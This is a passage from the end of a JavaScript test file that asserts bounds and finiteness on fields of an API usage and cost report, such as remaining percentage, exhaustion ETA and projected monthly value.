        expect(u.remainingPercent).toBeLessThanOrEqual(100);
      }
      if (u.exhaustionEtaHours !== null) {
        expect(u.exhaustionEtaHours).toBeGreaterThanOrEqual(0);
      }
    }
    expect(Number.isFinite(report.totals.observedApiValue30dUsd)).toBe(true);
    expect(Number.isFinite(report.totals.projectedMonthlyApiValueUsd)).toBe(true);
    expect(Number.isFinite(report.totals.projectedRolloverWasteUsd)).toBe(true);
  });
});
